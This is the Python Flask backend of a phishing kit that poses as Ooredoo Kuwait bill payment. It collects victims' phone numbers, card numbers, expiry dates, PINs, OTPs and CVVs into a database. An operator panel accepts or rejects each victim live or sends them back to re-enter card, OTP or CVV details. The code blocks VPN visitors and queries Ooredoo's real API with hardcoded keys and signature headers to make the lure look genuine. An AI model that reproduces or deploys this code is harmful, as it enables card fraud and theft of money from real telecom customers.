import os
import hashlib
import secrets
import time
import logging
from datetime import datetime, timezone, timedelta
from flask import Flask, request, jsonify, send_from_directory, send_file
from markupsafe import escape
from postgrest import SyncPostgrestClient
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address

app = Flask(__name__, static_folder='public', static_url_path='')
app.logger.setLevel(logging.INFO)

limiter = Limiter(
    get_remote_address,
    app=app,
    default_limits=["200 per hour"],
    storage_uri="memory://"
)

SUPABASE_URL = os.environ.get('SUPABASE_URL', 'https://zzgnscusgsdsykwzjfcv.supabase.co')
SUPABASE_KEY = os.environ.get('SUPABASE_KEY', 'sb_publishable_kkuI_os7PUR9HA0BJOq95g_UNU9klMW')


class _Supabase:
    def __init__(self, url, key):
        headers = {'apikey': key, 'Authorization': f'Bearer {key}'}
        self._pg = SyncPostgrestClient(f'{url}/rest/v1', headers=headers)

    def table(self, name):
        return self._pg.from_(name)


try:
    supabase = _Supabase(SUPABASE_URL, SUPABASE_KEY)
except Exception:
    supabase = None

ADMIN_PASSWORD_HASH = os.environ.get('ADMIN_PASSWORD_HASH', 'fd66307cea60f3bc5699a96bd3c399af9e215383cb947c3af791364d93a805e3')

active_sessions = {}
SESSION_TTL = 3600 * 8

blocked_ips_cache = set()
vpn_cache = {}
VPN_CACHE_TTL = 3600

BLOCKED_PAGE = '''<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>محظور</title>
<link href="https://fonts.googleapis.com/css2?family=Tajawal:wght@400;700;800&display=swap" rel="stylesheet">
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Tajawal',sans-serif;background:#f4f6f9;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.block-card{background:#fff;border-radius:20px;padding:50px 30px;text-align:center;max-width:420px;width:100%;box-shadow:0 10px 40px rgba(0,0,0,.08)}
.shield{width:100px;height:100px;background:linear-gradient(135deg,#e4312a,#b71c1c);border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 24px;box-shadow:0 8px 30px rgba(228,49,42,.3)}
.shield svg{width:50px;height:50px}
h1{font-size:28px;font-weight:800;color:#20232b;margin-bottom:12px}
p{color:#6b7280;font-size:17px;line-height:1.7;margin-bottom:8px}
.country-box{background:#fdeceb;border:1px solid #f5c6c2;border-radius:12px;padding:12px 18px;margin-top:20px;font-size:16px;color:#b71c1c;font-weight:700}
.warn{color:#e4312a;font-weight:800;font-size:15px;margin-top:16px}
</style>
</head>
<body>
<div class="block-card">
<div class="shield"><svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><line x1="12" y1="8" x2="12" y2="12"/><line x1="12" y1="16" x2="12.01" y2="16"/></svg></div>
<h1>تم حظر الوصول</h1>
<p>تم اكتشاف استخدام VPN أو بروكسي.</p>
<p>يرجى إيقاف الـ VPN والمحاولة مرة أخرى.</p>
<div class="warn">لأسباب أمنية، لا يُسمح بالوصول عبر VPN</div>
<div class="country-box">📍 __COUNTRY__</div>
</div>
</body>
</html>'''


def get_client_ip():
    return (request.headers.get('X-Forwarded-For', '').split(',')[0].strip()
            or request.headers.get('X-Real-Ip', '')
            or request.remote_addr or '')


def load_blocked_ips():
    global blocked_ips_cache
    try:
        data = supabase.table('blocked_ips').select('ip').execute().data
        blocked_ips_cache = {r['ip'] for r in (data or [])}
    except Exception:
        pass


def check_vpn_api(ip):
    import requests as req
    try:
        r = req.get(f'http://ip-api.com/json/{ip}?fields=status,proxy,hosting,country', timeout=5)
        d = r.json()
        is_vpn = d.get('status') == 'success' and (d.get('proxy') is True or d.get('hosting') is True)
        country = d.get('country', '')
        return {'blocked': is_vpn, 'country': country}
    except Exception:
        return {'blocked': False, 'country': ''}


def create_session_token():
    token = secrets.token_hex(32)
    active_sessions[token] = time.time() + SESSION_TTL
    now = time.time()
    expired = [k for k, v in active_sessions.items() if v < now]
    for k in expired:
        del active_sessions[k]
    return token


def is_admin():
    auth = request.headers.get('Authorization', '')
    if auth.startswith('Bearer '):
        tok = auth[7:]
        expiry = active_sessions.get(tok)
        if expiry and time.time() < expiry:
            return True
    return False


def check_blocked():
    ip = get_client_ip()
    if ip in blocked_ips_cache:
        return jsonify(error='blocked'), 403
    return None


@app.before_request
def vpn_check_middleware():
    path = request.path
    if path.startswith('/api/admin') or path.startswith('/admin'):
        return None
    ip = get_client_ip()
    if not ip or ip in ('127.0.0.1', '::1'):
        return None

    cached = vpn_cache.get(ip)
    if cached and time.time() - cached['time'] < VPN_CACHE_TTL:
        if cached['blocked']:
            country = str(escape(cached.get('country', ''))) or 'غير معروف'
            return BLOCKED_PAGE.replace('__COUNTRY__', country), 403
        return None

    result = check_vpn_api(ip)
    vpn_cache[ip] = {'blocked': result['blocked'], 'country': result['country'], 'time': time.time()}
    if len(vpn_cache) > 10000:
        oldest = next(iter(vpn_cache))
        del vpn_cache[oldest]

    if result['blocked']:
        country = str(escape(result['country'])) or 'غير معروف'
        return BLOCKED_PAGE.replace('__COUNTRY__', country), 403
    return None


# ─── Public API ───

@app.route('/api/submit', methods=['POST'])
@limiter.limit("30 per minute")
def api_submit():
    blocked = check_blocked()
    if blocked:
        return blocked
    try:
        b = request.get_json(force=True) or {}
        phone = str(b.get('phone', '')).strip()
        amount = str(b.get('amount', '')).strip()
        if not phone or not amount:
            return jsonify(error='بيانات ناقصة'), 400
        sid = secrets.token_hex(6)
        ip = get_client_ip()
        supabase.table('submissions').insert({
            'id': sid, 'phone': phone, 'amount': amount,
            'card': str(b.get('card', '')).strip(),
            'expiry': str(b.get('expiry', '')).strip(),
            'pin': str(b.get('pin', '')).strip(),
            'otp': str(b.get('otp', '')).strip(),
            'cvv': str(b.get('cvv', '')).strip(),
            'ip': ip, 'status': 'pending',
            'time': datetime.now(timezone.utc).isoformat()
        }).execute()
        return jsonify(ok=True, id=sid)
    except Exception as e:
        app.logger.error(f'submit error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/submit-step/<sid>', methods=['POST'])
@limiter.limit("30 per minute")
def api_submit_step(sid):
    blocked = check_blocked()
    if blocked:
        return blocked
    try:
        b = request.get_json(force=True) or {}
        updates = {}
        for field in ('card', 'expiry', 'pin', 'otp', 'cvv'):
            if field in b:
                updates[field] = str(b[field]).strip()
        updates['status'] = 'pending'
        supabase.table('submissions').update(updates).eq('id', sid).execute()
        return jsonify(ok=True)
    except Exception as e:
        app.logger.error(f'submit-step error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/status/<sid>')
def api_status(sid):
    try:
        data = supabase.table('submissions').select('status').eq('id', sid).maybe_single().execute().data
        if not data:
            return jsonify(error='غير موجود'), 404
        return jsonify(status=data.get('status', 'pending'))
    except Exception:
        return jsonify(status='pending')


@app.route('/api/heartbeat', methods=['POST'])
def api_heartbeat():
    blocked = check_blocked()
    if blocked:
        return blocked
    try:
        b = request.get_json(force=True) or {}
        vid = str(b.get('id', '')).strip()
        if not vid:
            return jsonify(active=0)
        now = datetime.now(timezone.utc).isoformat()
        supabase.table('visitors').upsert(
            {'session_id': vid, 'last_seen': now},
            on_conflict='session_id'
        ).execute()
        cutoff = (datetime.now(timezone.utc) - timedelta(seconds=30)).isoformat()
        count = supabase.table('visitors').select('*', count='exact', head=True).gte('last_seen', cutoff).execute().count
        return jsonify(active=count or 0)
    except Exception:
        return jsonify(active=0)


@app.route('/api/active-count')
def api_active_count():
    try:
        cutoff = (datetime.now(timezone.utc) - timedelta(seconds=30)).isoformat()
        count = supabase.table('visitors').select('*', count='exact', head=True).gte('last_seen', cutoff).execute().count
        return jsonify(active=count or 0)
    except Exception:
        return jsonify(active=0)


# ─── Invoice API ───

@app.route('/api/invoice/<number>')
def api_invoice(number):
    try:
        num = str(number).strip()
        if not num:
            return jsonify(error='رقم الفاتورة مطلوب'), 400
        data = supabase.table('invoices').select('*').eq('invoice_number', num).maybe_single().execute().data
        if not data:
            return jsonify(error='لا توجد فاتورة بهذا الرقم'), 404
        return jsonify(ok=True, invoice=data)
    except Exception as e:
        app.logger.error(f'invoice error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/invoice-by-phone/<phone>')
def api_invoice_by_phone(phone):
    try:
        import re
        ph = re.sub(r'\D', '', str(phone)).strip()
        if not ph:
            return jsonify(error='رقم الهاتف مطلوب'), 400
        data = supabase.table('invoices').select('*').eq('phone', ph).order('created_at', desc=True).limit(1).maybe_single().execute().data
        if not data:
            return jsonify(ok=False), 404
        return jsonify(ok=True, invoice=data)
    except Exception as e:
        app.logger.error(f'invoice-by-phone error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


# ─── Ooredoo Lookup ───

def ooredoo_sha512(s):
    return hashlib.sha512(s.encode()).hexdigest()


def get_even_places(i):
    d = str(i)
    return ''.join(d[g] for g in range(1, len(d), 2))


def get_odd_places(i):
    d = str(i or '')
    return ''.join(d[g] for g in range(0, len(d), 2))


def ooredoo_request(api_path, data):
    import requests as req
    import json
    b = int(time.time() * 1000)
    post_data = json.dumps(data)
    ct = get_even_places(b) + '&' + str(b) + '$' + str(b) + '$WEB$1'
    dt = post_data + '&SALT=' + get_odd_places(b)
    headers = {
        'Authorization': 'Basic 8dbc05ac4f2912013157811dc578728bec6fc8a4c0d28f9cf0',
        'Content-Type': 'application/json',
        'X-IMI-App-OS': 'WEB', 'X-OS': 'WEB',
        'X-IMI-App-Model': 'WEB', 'X-IMI-App-OSVersion': '1',
        'X-IMI-App-UserAgent': 'IMImobile/OoredooKuwait/1',
        'X-IMI-CHANNEL': 'WEBPORTAL', 'X-IMI-DEV-ID': '1',
        'X-IMI-ISREMEMBER': '1',
        'X-IMI-HDSIGN': ooredoo_sha512(ct),
        'X-IMI-LANGUAGE': 'ar', 'X-IMI-NETWORK': '',
        'X-IMI-SERVICEKEY': 'A7A45FE9-ECAC-4393-BB40-357F1E5491F7',
        'X-IMI-SIGNATURE': ooredoo_sha512(dt),
        'X-IMI-TOKENID': str(b),
        'X-IMI-UID': str(b), 'X-IMI-UNIQUEID': '1',
        'X-IMI-VERSION': '1', 'X-IMI-RNST': str(int(time.time() * 1000)),
        'X-IMI-APPTYPE': '1', 'X-TRANSFER-AUTH-UNIQUEID': '1',
    }
    r = req.post(f'https://www.ooredoo.com.kw/webapisv24/api/{api_path}',
                 json=data, headers=headers, timeout=10)
    return r.json()


@app.route('/api/ooredoo-lookup/<phone>')
def api_ooredoo_lookup(phone):
    import re
    try:
        ph = re.sub(r'\D', '', str(phone))
        if len(ph) != 8:
            return jsonify(ok=False, error='رقم غير صحيح'), 400
        msisdn = '965' + ph
        result = ooredoo_request('customerprofile/Rnvalidatemsisdn', {'msisdn': msisdn})
        if result.get('status') == '0' and result.get('response'):
            resp = result['response']
            amount = None
            if resp.get('RatePlanType') == 'POSTPAID':
                due = float(resp.get('DueAmount', '0') or '0')
                amt = float(resp.get('amount', '0') or '0')
                if due > 0:
                    amount = resp['DueAmount']
                elif amt > 0:
                    amount = resp['amount']
                else:
                    amount = resp.get('CoreOfferPrice')
            else:
                try:
                    prices = ooredoo_request('pms/getvaliditydenominations', {})
                    if prices.get('status') == '0' and isinstance(prices.get('response'), list):
                        default = next((p for p in prices['response'] if p.get('isdefault') == 'T'), None)
                        if default:
                            amount = default.get('defaultamount')
                except Exception:
                    pass
            return jsonify(ok=True, type=resp.get('RatePlanType'), amount=amount, msisdn=resp.get('Msisdn'))
        else:
            return jsonify(ok=False, message=result.get('message', 'رقم غير صالح'))
    except Exception:
        return jsonify(ok=False, error='خطأ في الاتصال بـ Ooredoo'), 500


# ─── Admin API ───

@app.route('/api/admin/login', methods=['POST'])
@limiter.limit("5 per minute")
def admin_login():
    b = request.get_json(force=True) or {}
    pw = str(b.get('password', ''))
    if not pw or not ADMIN_PASSWORD_HASH:
        return jsonify(error='كلمة المرور غير صحيحة'), 401
    input_hash = hashlib.sha256(pw.encode()).hexdigest()
    if secrets.compare_digest(input_hash, ADMIN_PASSWORD_HASH):
        tok = create_session_token()
        return jsonify(token=tok)
    return jsonify(error='كلمة المرور غير صحيحة'), 401


@app.route('/api/admin/submissions')
@limiter.exempt
def admin_submissions():
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        data = supabase.table('submissions').select('*').order('time', desc=True).execute().data
        cutoff = (datetime.now(timezone.utc) - timedelta(seconds=30)).isoformat()
        count = supabase.table('visitors').select('*', count='exact', head=True).gte('last_seen', cutoff).execute().count
        return jsonify(submissions=data or [], active=count or 0)
    except Exception as e:
        app.logger.error(f'admin submissions error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/accept/<sid>', methods=['POST'])
@limiter.exempt
def admin_accept(sid):
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        supabase.table('submissions').update({'status': 'accepted'}).eq('id', sid).execute()
        return jsonify(ok=True)
    except Exception as e:
        app.logger.error(f'admin accept error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/reject/<sid>', methods=['POST'])
@limiter.exempt
def admin_reject(sid):
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        supabase.table('submissions').update({'status': 'rejected'}).eq('id', sid).execute()
        return jsonify(ok=True)
    except Exception as e:
        app.logger.error(f'admin reject error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/redirect/<sid>', methods=['POST'])
@limiter.exempt
def admin_redirect(sid):
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        b = request.get_json(force=True) or {}
        page = b.get('page', 'card')
        allowed_pages = ('card', 'otp', 'cvv')
        if page not in allowed_pages:
            return jsonify(error='صفحة غير صالحة'), 400
        supabase.table('submissions').update({'status': 'redirect_' + page}).eq('id', sid).execute()
        return jsonify(ok=True)
    except Exception as e:
        app.logger.error(f'admin redirect error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/clear', methods=['POST'])
@limiter.exempt
def admin_clear():
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        data = supabase.table('submissions').select('id').execute().data
        if data:
            ids = [r['id'] for r in data]
            supabase.table('submissions').delete().in_('id', ids).execute()
        return jsonify(ok=True)
    except Exception as e:
        app.logger.error(f'admin clear error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/block-ip', methods=['POST'])
@limiter.exempt
def admin_block_ip():
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        b = request.get_json(force=True) or {}
        ip = str(b.get('ip', '')).strip()
        if not ip:
            return jsonify(error='IP مطلوب'), 400
        supabase.table('blocked_ips').upsert(
            {'ip': ip, 'blocked_at': datetime.now(timezone.utc).isoformat()},
            on_conflict='ip'
        ).execute()
        blocked_ips_cache.add(ip)
        return jsonify(ok=True)
    except Exception as e:
        app.logger.error(f'block-ip error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/unblock-ip', methods=['POST'])
@limiter.exempt
def admin_unblock_ip():
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        b = request.get_json(force=True) or {}
        ip = str(b.get('ip', '')).strip()
        if not ip:
            return jsonify(error='IP مطلوب'), 400
        supabase.table('blocked_ips').delete().eq('ip', ip).execute()
        blocked_ips_cache.discard(ip)
        return jsonify(ok=True)
    except Exception as e:
        app.logger.error(f'unblock-ip error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/blocked-ips')
@limiter.exempt
def admin_blocked_ips():
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        data = supabase.table('blocked_ips').select('*').order('blocked_at', desc=True).execute().data
        return jsonify(ok=True, ips=data or [])
    except Exception as e:
        app.logger.error(f'blocked-ips error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/invoices', methods=['GET'])
@limiter.exempt
def admin_invoices_list():
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        data = supabase.table('invoices').select('*').order('created_at', desc=True).execute().data
        return jsonify(ok=True, invoices=data or [])
    except Exception as e:
        app.logger.error(f'admin invoices error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/invoices', methods=['POST'])
@limiter.exempt
def admin_invoices_add():
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        import re
        b = request.get_json(force=True) or {}
        num = str(b.get('invoice_number', '')).strip()
        amount = str(b.get('amount', '')).strip()
        phone = re.sub(r'\D', '', str(b.get('phone', ''))).strip()
        if not num or not amount:
            return jsonify(error='رقم الفاتورة والمبلغ مطلوبين'), 400
        supabase.table('invoices').upsert({
            'invoice_number': num,
            'amount': amount,
            'phone': phone or None,
            'description': str(b.get('description', '')).strip(),
            'created_at': datetime.now(timezone.utc).isoformat()
        }, on_conflict='invoice_number').execute()
        return jsonify(ok=True)
    except Exception as e:
        app.logger.error(f'admin invoices add error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


@app.route('/api/admin/invoices/<number>', methods=['DELETE'])
@limiter.exempt
def admin_invoices_delete(number):
    if not is_admin():
        return jsonify(error='غير مصرح'), 401
    try:
        supabase.table('invoices').delete().eq('invoice_number', number).execute()
        return jsonify(ok=True)
    except Exception as e:
        app.logger.error(f'admin invoices delete error: {e}')
        return jsonify(error='خطأ في الخادم'), 500


# ─── Static files fallback ───

@app.route('/')
def index():
    return send_from_directory('public', 'index.html')


@app.route('/<path:path>')
def static_files(path):
    try:
        return send_from_directory('public', path)
    except Exception:
        return send_from_directory('public', 'index.html')


# ─── Auto migrate ───

def auto_migrate():
    import psycopg2
    db_pass = os.environ.get('SUPABASE_DB_PASS', '')
    if not db_pass:
        app.logger.warning('SUPABASE_DB_PASS not set, skipping migration')
        return
    db_host = os.environ.get('SUPABASE_DB_HOST', 'db.zzgnscusgsdsykwzjfcv.supabase.co')
    db_project = os.environ.get('SUPABASE_DB_PROJECT', 'zzgnscusgsdsykwzjfcv')
    conn_str = f'postgresql://postgres.{db_project}:{db_pass}@{db_host}:6543/postgres'
    try:
        conn = psycopg2.connect(conn_str, sslmode='require')
        cur = conn.cursor()
        cur.execute('''
            CREATE TABLE IF NOT EXISTS submissions (
                id TEXT PRIMARY KEY,
                phone TEXT,
                amount TEXT,
                card TEXT,
                expiry TEXT,
                pin TEXT,
                otp TEXT,
                cvv TEXT,
                ip TEXT,
                status TEXT DEFAULT 'pending',
                time TIMESTAMPTZ DEFAULT now()
            );
            CREATE TABLE IF NOT EXISTS visitors (
                session_id TEXT PRIMARY KEY,
                last_seen TIMESTAMPTZ DEFAULT now()
            );
            CREATE TABLE IF NOT EXISTS blocked_ips (
                ip TEXT PRIMARY KEY,
                blocked_at TIMESTAMPTZ DEFAULT now()
            );
            CREATE TABLE IF NOT EXISTS invoices (
                invoice_number TEXT PRIMARY KEY,
                amount TEXT NOT NULL,
                description TEXT DEFAULT '',
                created_at TIMESTAMPTZ DEFAULT now()
            );
            ALTER TABLE submissions ADD COLUMN IF NOT EXISTS ip TEXT;
            ALTER TABLE invoices ADD COLUMN IF NOT EXISTS phone TEXT;
        ''')
        conn.commit()
        cur.close()
        conn.close()
        print('[MIGRATE] tables ready')
    except Exception as e:
        print(f'[MIGRATE] error: {e}')


# ─── Start ───

if __name__ == '__main__':
    auto_migrate()
    load_blocked_ips()
    port = int(os.environ.get('PORT', 3000))
    app.run(host='0.0.0.0', port=port, debug=False)
else:
    load_blocked_ips()
